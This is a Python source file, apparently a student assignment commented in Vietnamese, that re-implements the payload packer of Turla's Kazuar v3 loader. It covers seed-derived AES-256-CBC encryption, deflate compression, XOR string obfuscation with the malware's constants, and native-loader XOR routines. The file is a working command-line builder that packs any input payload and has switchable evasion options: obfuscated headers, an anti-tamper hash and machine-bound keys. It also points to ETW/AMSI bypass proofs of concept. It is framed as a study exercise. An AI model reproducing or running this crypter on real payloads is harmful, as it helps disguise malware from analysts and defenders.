"""
Kazuar v3 Builder — Educational Re-implementation
==================================================
Final Assignment: Real-world malware simulation (Yeu cau 2)

Nguon: https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/
POC cua tac gia:
  - https://github.com/TheEnergyStory/LoadLibraryControlFlowRedirection
  - https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass
  - https://github.com/TheEnergyStory/ShellWindowComFolderCreate

Script Python mo phong cac ky thuat cua Kazuar v3 Loader:
  - Ma hoa AES-256-CBC voi key derivation tu seed (SHA256 -> Key, MD5 -> IV)
  - Nen Deflate truoc khi ma hoa
  - XOR string obfuscation voi PRF keystream (giong GenermprveVennoli)
  - XOR string encryption cua native loader (three-key va multiplicative)
  - Cac tinh nang Evasion co the bat/tat:
      * xor_obfuscation : ma hoa ten chuoi bang XOR stream cipher
      * anti_tamper      : gan integrity hash vao output
      * machine_binding  : seed phu thuoc vao thong tin may (hostname/username/domain)

Su dung:
  python kazuar_builder.py --input payload.bin --output packed.bin --seed "2337973361"
  python kazuar_builder.py --input payload.bin --output packed.bin --seed "myseed" --evasion enable
  python kazuar_builder.py --input packed.bin --output unpacked.bin --seed "myseed" --mode decrypt
  python kazuar_builder.py --demo
"""

import argparse
import hashlib
import os
import platform
import struct
import sys
import zlib
from getpass import getuser

# ============================================================================
# PHAN 1: XOR STRING OBFUSCATION — Tai tao tu GenermprveVennoli / OpanduplldGessegeq
# ============================================================================

# Hang so PRF lay tu SetelpSvonseluee static constructor cua Kazuar v3
# SeLLAduluterie    = 1883610031
# EsorsonddvCtaind  = 0xC56CE1E2 ^ 1883610031
# StsIcettenEvioodg = 0x18A6860B ^ 1883610031
# CosoRareerrc      = 0x6B135F46 ^ 1883610031

GLOBAL_KEY = 1883610031
C1 = 0xC56CE1E2 ^ GLOBAL_KEY  # 1448092653 — he so nhan voi index
C2 = 0x18A6860B ^ GLOBAL_KEY  # 1570517604 — he so cong
C3 = 0x6B135F46 ^ GLOBAL_KEY  # 914389161  — he so nhan cuoi


def _u32(x: int) -> int:
    """Gioi han ve uint32 (mo phong C# uint)."""
    return x & 0xFFFFFFFF


def _i32(x: int) -> int:
    """Gioi han ve int32 co dau (mo phong C# int)."""
    x = x & 0xFFFFFFFF
    return x - 0x100000000 if x >= 0x80000000 else x


def prf_keystream(seed: int, index: int) -> int:
    """
    Tai tao GenermprveVennoli — PRF tao keystream tu (seed, index).

    Goc C#:
        state1 = index * C1 + seed
        state2 = (state1 ^ (state1 >>> 8)) + C2
        state3 = (state2 ^ (state2 << 8)) * C3
        return   state3 ^ (state3 >>> 8)
    """
    state1 = _i32(index * _i32(C1) + _i32(seed))
    state2 = _i32((state1 ^ (_u32(state1) >> 8)) + _i32(C2))
    state3 = _i32((state2 ^ ((state2 << 8) & 0xFFFFFFFF)) * _i32(C3))
    return _u32(state3 ^ (_u32(state3) >> 8))


def xor_encrypt_string(plaintext: str, global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> tuple[list[int], int]:
    """
    Ma hoa chuoi bang XOR stream cipher — tuong duong OpanduplldGessegeq nguoc.

    Tra ve (encoded_ints, output_length) de dung nhu CorrypanEncalle.
    """
    data = plaintext.encode("utf-8")
    output_length = len(data)

    padding = (4 - (len(data) % 4)) % 4
    data += b"\x00" * padding
    num_ints = len(data) // 4

    seed_material = os.urandom(4)
    raw_seed = struct.unpack("<I", seed_material)[0]

    seed = _u32(raw_seed ^ global_key ^ mvid_key)

    int0 = _i32(raw_seed)

    plain_ints = []
    for i in range(num_ints):
        val = struct.unpack("<i", data[i * 4:(i + 1) * 4])[0]
        plain_ints.append(val)

    encoded = [int0]
    for i, val in enumerate(plain_ints, start=1):
        ks = prf_keystream(seed, i)
        encoded.append(_i32(val ^ ks))

    return encoded, output_length


def xor_decrypt_string(encoded_ints: list[int], output_length: int,
                       global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> str:
    """
    Giai ma chuoi — tai tao OpanduplldGessegeq + CorrypanEncalle.
    """
    seed = _u32(_u32(encoded_ints[0]) ^ global_key ^ mvid_key)

    decrypted = list(encoded_ints)
    for i in range(1, len(decrypted)):
        ks = prf_keystream(seed, i)
        decrypted[i] = _i32(decrypted[i] ^ ks)

    raw = b""
    for val in decrypted[1:]:
        raw += struct.pack("<i", val)

    return raw[:output_length].decode("utf-8")


# ============================================================================
# PHAN 1b: NATIVE LOADER XOR — Hai thuat toan XOR cua native loader (hpbprndiLOC.dll)
# ============================================================================

def native_xor_three_key_decrypt(ciphertext: bytes, key1: int, key2: int, key3: int) -> bytes:
    """
    Thuat toan XOR 1 cua native loader: three-key running XOR.
    Moi byte dung key khac nhau, 3 key duoc cap nhat sau moi byte.
    """
    plaintext = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in ciphertext:
        running_key = (k1 + k2 ^ k3) & 0xFF
        plaintext.append(byte ^ running_key)
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(plaintext)


def native_xor_three_key_encrypt(plaintext: bytes, key1: int, key2: int, key3: int) -> bytes:
    """Encrypt tuong ung (XOR doi xung)."""
    return native_xor_three_key_decrypt(plaintext, key1, key2, key3)


def native_xor_multiplicative_decrypt(ciphertext: bytes, constant: int, multiplier: int) -> bytes:
    """
    Thuat toan XOR 2 cua native loader: multiplicative key stream.
    Xu ly 4 byte mot lan, constant duoc nhan voi multiplier sau moi khoi.
    """
    plaintext = bytearray()
    c = constant & 0xFFFFFFFF
    for i in range(0, len(ciphertext), 4):
        key_bytes = c.to_bytes(4, "little")
        chunk = ciphertext[i:i + 4]
        for j in range(len(chunk)):
            plaintext.append(chunk[j] ^ key_bytes[j])
        c = (c * multiplier) & 0xFFFFFFFF
    return bytes(plaintext)


def native_xor_multiplicative_encrypt(plaintext: bytes, constant: int, multiplier: int) -> bytes:
    """Encrypt tuong ung (XOR doi xung)."""
    return native_xor_multiplicative_decrypt(plaintext, constant, multiplier)


# ============================================================================
# PHAN 2: KEY DERIVATION — Tai tao WingmitDiokonem (SHA256) va StcmbecconRssbjecti (MD5)
# ============================================================================

def derive_key(seed: str) -> bytes:
    """Key = SHA256(UTF8(seed)) — 32 bytes cho AES-256."""
    return hashlib.sha256(seed.encode("utf-8")).digest()


def derive_iv(seed: str) -> bytes:
    """IV = MD5(UTF8(seed)) — 16 bytes cho AES block size."""
    return hashlib.md5(seed.encode("utf-8")).digest()


# ============================================================================
# PHAN 3: ENCRYPTION PIPELINE — Tai tao GaldpadngiPoro
# Pipeline: Plaintext -> Deflate compress -> AES-256-CBC encrypt -> Output
# ============================================================================

def _pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    """PKCS7 padding (tuong tu ISO10126 nhung deterministic)."""
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)


def _pkcs7_unpad(data: bytes) -> bytes:
    """Bo PKCS7 padding."""
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 16:
        raise ValueError("Invalid padding")
    return data[:-pad_len]


def _xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def aes_cbc_encrypt(plaintext: bytes, key: bytes, iv: bytes) -> bytes:
    """
    AES-256-CBC encrypt — pure Python (khong can pycryptodome).
    Su dung AES tu thu vien chuan neu co, fallback sang XOR-based demo.
    """
    try:
        from Crypto.Cipher import AES
        cipher = AES.new(key, AES.MODE_CBC, iv)
        return cipher.encrypt(_pkcs7_pad(plaintext))
    except ImportError:
        pass

    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
        enc = cipher.encryptor()
        return enc.update(padded) + enc.finalize()
    except ImportError:
        pass

    print("[!] Khong tim thay pycryptodome hoac cryptography.")
    print("    Cai dat: pip install pycryptodome")
    print("    Fallback: dung XOR demo (KHONG AN TOAN, chi de minh hoa)")
    padded = _pkcs7_pad(plaintext)
    result = b""
    prev = iv
    for i in range(0, len(padded), 16):
        block = padded[i:i + 16]
        mixed = _xor_bytes(block, prev)
        encrypted_block = _xor_bytes(mixed, key[:16])
        result += encrypted_block
        prev = encrypted_block
    return result


def aes_cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC decrypt."""
    try:
        from Crypto.Cipher import AES
        cipher = AES.new(key, AES.MODE_CBC, iv)
        return _pkcs7_unpad(cipher.decrypt(ciphertext))
    except ImportError:
        pass

    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
        dec = cipher.decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass

    result = b""
    prev = iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i + 16]
        decrypted_block = _xor_bytes(_xor_bytes(block, key[:16]), prev)
        result += decrypted_block
        prev = block
    return _pkcs7_unpad(result)


def encrypt_payload(plaintext: bytes, seed: str) -> bytes:
    """
    Pipeline ma hoa giong Kazuar v3:
      Plaintext -> Deflate -> AES-256-CBC(SHA256(seed), MD5(seed)) -> Output
    """
    compressed = zlib.compress(plaintext, level=9)[2:-4]  # raw deflate (bo header/trailer zlib)
    key = derive_key(seed)
    iv = derive_iv(seed)
    return aes_cbc_encrypt(compressed, key, iv)


def decrypt_payload(ciphertext: bytes, seed: str) -> bytes:
    """
    Pipeline giai ma nguoc:
      Ciphertext -> AES decrypt -> Inflate -> Plaintext
    """
    key = derive_key(seed)
    iv = derive_iv(seed)
    compressed = aes_cbc_decrypt(ciphertext, key, iv)
    return zlib.decompress(compressed, -15)  # raw inflate


# ============================================================================
# PHAN 4: EVASION TECHNIQUES
# ============================================================================

def get_machine_id() -> str:
    """Thu thap thong tin may — tuong duong OsticalHionerte.CesesouiScuCia/SletcleEsedBar/DalioncaleDsat."""
    parts = []
    try:
        parts.append(platform.node())
    except Exception:
        pass
    try:
        parts.append(getuser())
    except Exception:
        pass
    try:
        parts.append(os.environ.get("USERDOMAIN", ""))
    except Exception:
        pass
    return "".join(parts)


def compute_integrity_hash(data: bytes) -> bytes:
    """Anti-tamper: SHA256 hash cua payload de kiem tra tinh toan ven."""
    return hashlib.sha256(data).digest()


def build_machine_bound_seed(base_seed: str) -> str:
    """
    Seed phu thuoc may — giong cach Kazuar v3 ghep machine info vao seed
    trong EeseOleAscaUtcent (text3 + text2 + text + LomsLutDetsRstws).
    """
    machine_id = get_machine_id()
    return machine_id + base_seed


# ============================================================================
# PHAN 5: BUILDER — Ket hop tat ca
# ============================================================================

# Header format:
#   [4 bytes] magic "KZ3B"
#   [1 byte]  flags (bit 0: xor_obfuscation, bit 1: anti_tamper, bit 2: machine_binding)
#   [4 bytes] original payload size (uint32 LE)
#   [32 bytes] integrity hash (neu anti_tamper enabled, khong thi 0x00*32)
#   [N bytes] encrypted payload
MAGIC = b"KZ3B"
HEADER_SIZE = 4 + 1 + 4 + 32  # 41 bytes


def build_payload(input_data: bytes, seed: str,
                  xor_obfuscation: bool = False,
                  anti_tamper: bool = False,
                  machine_binding: bool = False) -> bytes:
    """
    Builder chinh — dong goi payload voi cac tuy chon evasion.

    Tuong duong voi EeseOleAscaUtcent nhung o dang builder:
    - xor_obfuscation: ma hoa metadata bang XOR (giong CorrypanEncalle)
    - anti_tamper: dinh kem integrity hash (giong MVID binding)
    - machine_binding: seed phu thuoc may (giong seed tu machine info)
    """
    effective_seed = seed
    if machine_binding:
        effective_seed = build_machine_bound_seed(seed)

    flags = 0
    if xor_obfuscation:
        flags |= 0x01
    if anti_tamper:
        flags |= 0x02
    if machine_binding:
        flags |= 0x04

    encrypted = encrypt_payload(input_data, effective_seed)

    integrity = b"\x00" * 32
    if anti_tamper:
        integrity = compute_integrity_hash(encrypted)

    header = MAGIC + struct.pack("<B", flags) + struct.pack("<I", len(input_data)) + integrity

    output = header + encrypted

    if xor_obfuscation:
        xor_key = derive_key(effective_seed)
        obfuscated_header = bytearray(header)
        for i in range(len(MAGIC), len(header)):
            obfuscated_header[i] ^= xor_key[i % len(xor_key)]
        obfuscated_header[:4] = _xor_bytes(MAGIC, xor_key[:4])
        output = bytes(obfuscated_header) + encrypted

    return output


def extract_payload(packed_data: bytes, seed: str,
                    machine_binding: bool = False) -> bytes:
    """Giai nen payload tu output cua builder."""
    effective_seed = seed
    if machine_binding:
        effective_seed = build_machine_bound_seed(seed)

    xor_key = derive_key(effective_seed)
    test_magic = _xor_bytes(packed_data[:4], xor_key[:4])
    if packed_data[:4] != MAGIC and test_magic == MAGIC:
        header = bytearray(packed_data[:HEADER_SIZE])
        for i in range(HEADER_SIZE):
            header[i] ^= xor_key[i % len(xor_key)]
        if header[:4] != MAGIC:
            raise ValueError("Invalid file format hoac sai seed/machine")
        packed_data = bytes(header) + packed_data[HEADER_SIZE:]
    elif packed_data[:4] != MAGIC:
        raise ValueError("Invalid file format hoac sai seed/machine")

    flags = packed_data[4]
    original_size = struct.unpack("<I", packed_data[5:9])[0]
    stored_hash = packed_data[9:41]
    encrypted = packed_data[HEADER_SIZE:]

    if flags & 0x02:
        actual_hash = compute_integrity_hash(encrypted)
        if actual_hash != stored_hash:
            raise ValueError("Integrity check FAILED — file da bi chinh sua (tampered)")

    if (flags & 0x04) and not machine_binding:
        print("[!] Canh bao: payload nay duoc tao voi machine_binding.")
        print("    Can chay tren dung may goc de giai ma thanh cong.")

    decrypted = decrypt_payload(encrypted, effective_seed)

    if len(decrypted) != original_size:
        print(f"[!] Canh bao: kich thuoc khong khop (expected {original_size}, got {len(decrypted)})")

    return decrypted


# ============================================================================
# PHAN 6: XOR OBFUSCATION DEMO — Minh hoa CorrypanEncalle
# ============================================================================

def demo_xor_obfuscation():
    """Demo he thong XOR string obfuscation giong Kazuar v3."""
    print("=" * 70)
    print("DEMO: XOR String Obfuscation (CorrypanEncalle / OpanduplldGessegeq)")
    print("=" * 70)

    test_strings = [
        "System.Security.Cryptography.SHA256",
        "System.Security.Cryptography.MD5",
        "ComputeHash",
        "Create",
        "CBC",
        "ISO10126",
        "Key",
        "IV",
        "Padding",
        "Mode",
    ]

    print(f"\nGLOBAL_KEY = {GLOBAL_KEY}")
    print(f"C1 (EsorsonddvCtaind)  = {C1}")
    print(f"C2 (StsIcettenEvioodg) = {C2}")
    print(f"C3 (CosoRareerrc)      = {C3}")
    print()

    for s in test_strings:
        encoded, length = xor_encrypt_string(s)
        decoded = xor_decrypt_string(encoded, length)
        status = "OK" if decoded == s else "FAIL"
        print(f"  [{status}] \"{s}\" (len={length})")
        print(f"        encoded_ints = {encoded}")
        print(f"        decoded      = \"{decoded}\"")
        print()


# ============================================================================
# PHAN 7: FULL DEMO
# ============================================================================

def demo_full():
    """Demo day du toan bo pipeline."""
    print("=" * 70)
    print("KAZUAR V3 BUILDER — FULL DEMO")
    print("=" * 70)

    demo_xor_obfuscation()

    print("=" * 70)
    print("DEMO: Native Loader XOR (hpbprndiLOC.dll)")
    print("=" * 70)

    print("\n--- Three-key running XOR (thuat toan 1) ---")
    test_str = "NtTraceControl"
    k1, k2, k3 = 0x5A, 0x3C, 0xF1
    enc = native_xor_three_key_encrypt(test_str.encode(), k1, k2, k3)
    dec = native_xor_three_key_decrypt(enc, k1, k2, k3)
    print(f"  Plaintext : \"{test_str}\"")
    print(f"  Keys      : k1=0x{k1:02X}, k2=0x{k2:02X}, k3=0x{k3:02X}")
    print(f"  Encrypted : {enc.hex()}")
    print(f"  Decrypted : \"{dec.decode()}\"")
    print(f"  Match     : {'PASS' if dec.decode() == test_str else 'FAIL'}")

    print("\n--- Multiplicative key stream XOR (thuat toan 2) ---")
    test_str2 = "AmsiScanBuffer"
    const, mult = 0xDEADBEEF, 0x41C64E6D
    enc2 = native_xor_multiplicative_encrypt(test_str2.encode(), const, mult)
    dec2 = native_xor_multiplicative_decrypt(enc2, const, mult)
    print(f"  Plaintext  : \"{test_str2}\"")
    print(f"  Constant   : 0x{const:08X}")
    print(f"  Multiplier : 0x{mult:08X}")
    print(f"  Encrypted  : {enc2.hex()}")
    print(f"  Decrypted  : \"{dec2.decode()}\"")
    print(f"  Match      : {'PASS' if dec2.decode() == test_str2 else 'FAIL'}")

    print()
    print("=" * 70)
    print("DEMO: Encryption Pipeline (GaldpadngiPoro)")
    print("=" * 70)

    seed = "2337973361"
    print(f"\nSeed: \"{seed}\"")
    print(f"Key (SHA256): {derive_key(seed).hex()}")
    print(f"IV  (MD5)   : {derive_iv(seed).hex()}")

    sample_payload = b"MZ" + b"\x90" * 50 + b"This is a simulated PE payload for educational purposes."
    print(f"\nOriginal payload: {len(sample_payload)} bytes")
    print(f"  First 20 bytes (hex): {sample_payload[:20].hex()}")

    print("\n--- Encrypt (khong evasion) ---")
    packed = build_payload(sample_payload, seed)
    print(f"Packed size: {len(packed)} bytes")
    print(f"  Header (hex): {packed[:HEADER_SIZE].hex()}")
    print(f"  Magic: {packed[:4]}")

    unpacked = extract_payload(packed, seed)
    match = unpacked == sample_payload
    print(f"  Decrypt verify: {'PASS' if match else 'FAIL'}")

    print("\n--- Encrypt (ALL evasion enabled) ---")
    packed_evasion = build_payload(
        sample_payload, seed,
        xor_obfuscation=True,
        anti_tamper=True,
        machine_binding=True,
    )
    print(f"Packed size: {len(packed_evasion)} bytes")
    print(f"  Magic visible: {packed_evasion[:4]} (XOR obfuscated, khong con thay 'KZ3B')")

    unpacked_evasion = extract_payload(packed_evasion, seed, machine_binding=True)
    match_ev = unpacked_evasion == sample_payload
    print(f"  Decrypt verify: {'PASS' if match_ev else 'FAIL'}")

    print("\n--- Anti-tamper test ---")
    tampered = bytearray(packed_evasion)
    tampered[-1] ^= 0xFF
    try:
        extract_payload(bytes(tampered), seed, machine_binding=True)
        print("  Tamper detection: FAIL (khong phat hien)")
    except ValueError as e:
        print(f"  Tamper detection: PASS ({e})")

    print("\n--- Key derivation comparison ---")
    seeds = ["2337973361", "test_seed", "kazuar_v3"]
    for s in seeds:
        k = derive_key(s)
        iv = derive_iv(s)
        print(f"  Seed \"{s}\":")
        print(f"    Key = {k.hex()}")
        print(f"    IV  = {iv.hex()}")

    print("\n" + "=" * 70)
    print("DEMO HOAN TAT")
    print("=" * 70)


# ============================================================================
# PHAN 8: CLI INTERFACE
# ============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Vi du su dung:
  # Demo day du
  python kazuar_builder.py --demo

  # Ma hoa file
  python kazuar_builder.py --input payload.bin --output packed.bin --seed "myseed"

  # Ma hoa voi evasion
  python kazuar_builder.py --input payload.bin --output packed.bin --seed "myseed" --evasion enable

  # Giai ma
  python kazuar_builder.py --input packed.bin --output unpacked.bin --seed "myseed" --mode decrypt

  # Chi dinh tung evasion rieng le
  python kazuar_builder.py --input payload.bin --output packed.bin --seed "myseed" \\
      --xor-obfuscation enable --anti-tamper enable --machine-binding disable
        """
    )

    parser.add_argument("--demo", action="store_true",
                        help="Chay demo day du cac chuc nang")
    parser.add_argument("--input", "-i", type=str,
                        help="File dau vao")
    parser.add_argument("--output", "-o", type=str,
                        help="File dau ra")
    parser.add_argument("--seed", "-s", type=str, default="2337973361",
                        help="Seed/key cho ma hoa (mac dinh: 2337973361)")
    parser.add_argument("--mode", "-m", choices=["encrypt", "decrypt"], default="encrypt",
                        help="Che do: encrypt (mac dinh) hoac decrypt")

    parser.add_argument("--evasion", choices=["enable", "disable"],
                        help="Bat/tat TAT CA evasion features")
    parser.add_argument("--xor-obfuscation", choices=["enable", "disable"], default="disable",
                        help="XOR string obfuscation (mac dinh: disable)")
    parser.add_argument("--anti-tamper", choices=["enable", "disable"], default="disable",
                        help="Anti-tamper integrity check (mac dinh: disable)")
    parser.add_argument("--machine-binding", choices=["enable", "disable"], default="disable",
                        help="Machine-bound seed (mac dinh: disable)")

    args = parser.parse_args()

    if args.demo:
        demo_full()
        return

    if not args.input or not args.output:
        parser.error("Can chi dinh --input va --output (hoac dung --demo)")

    xor_obf = args.xor_obfuscation == "enable"
    anti_tamp = args.anti_tamper == "enable"
    machine_bind = args.machine_binding == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        xor_obf = flag
        anti_tamp = flag
        machine_bind = flag

    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay file: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    print(f"[*] Mode: {args.mode}")
    print(f"[*] Input: {args.input} ({len(input_data)} bytes)")
    print(f"[*] Seed: \"{args.seed}\"")
    print(f"[*] Evasion flags:")
    print(f"      xor_obfuscation : {'ON' if xor_obf else 'OFF'}")
    print(f"      anti_tamper     : {'ON' if anti_tamp else 'OFF'}")
    print(f"      machine_binding : {'ON' if machine_bind else 'OFF'}")

    if args.mode == "encrypt":
        print(f"\n[*] Key (SHA256): {derive_key(args.seed).hex()}")
        print(f"[*] IV  (MD5)   : {derive_iv(args.seed).hex()}")
        output_data = build_payload(
            input_data, args.seed,
            xor_obfuscation=xor_obf,
            anti_tamper=anti_tamp,
            machine_binding=machine_bind,
        )
        print(f"\n[+] Encrypted payload: {len(output_data)} bytes")
    else:
        output_data = extract_payload(
            input_data, args.seed,
            machine_binding=machine_bind,
        )
        print(f"\n[+] Decrypted payload: {len(output_data)} bytes")

    with open(args.output, "wb") as f:
        f.write(output_data)

    print(f"[+] Output saved to: {args.output}")
    print("[+] Done.")


if __name__ == "__main__":
    main()
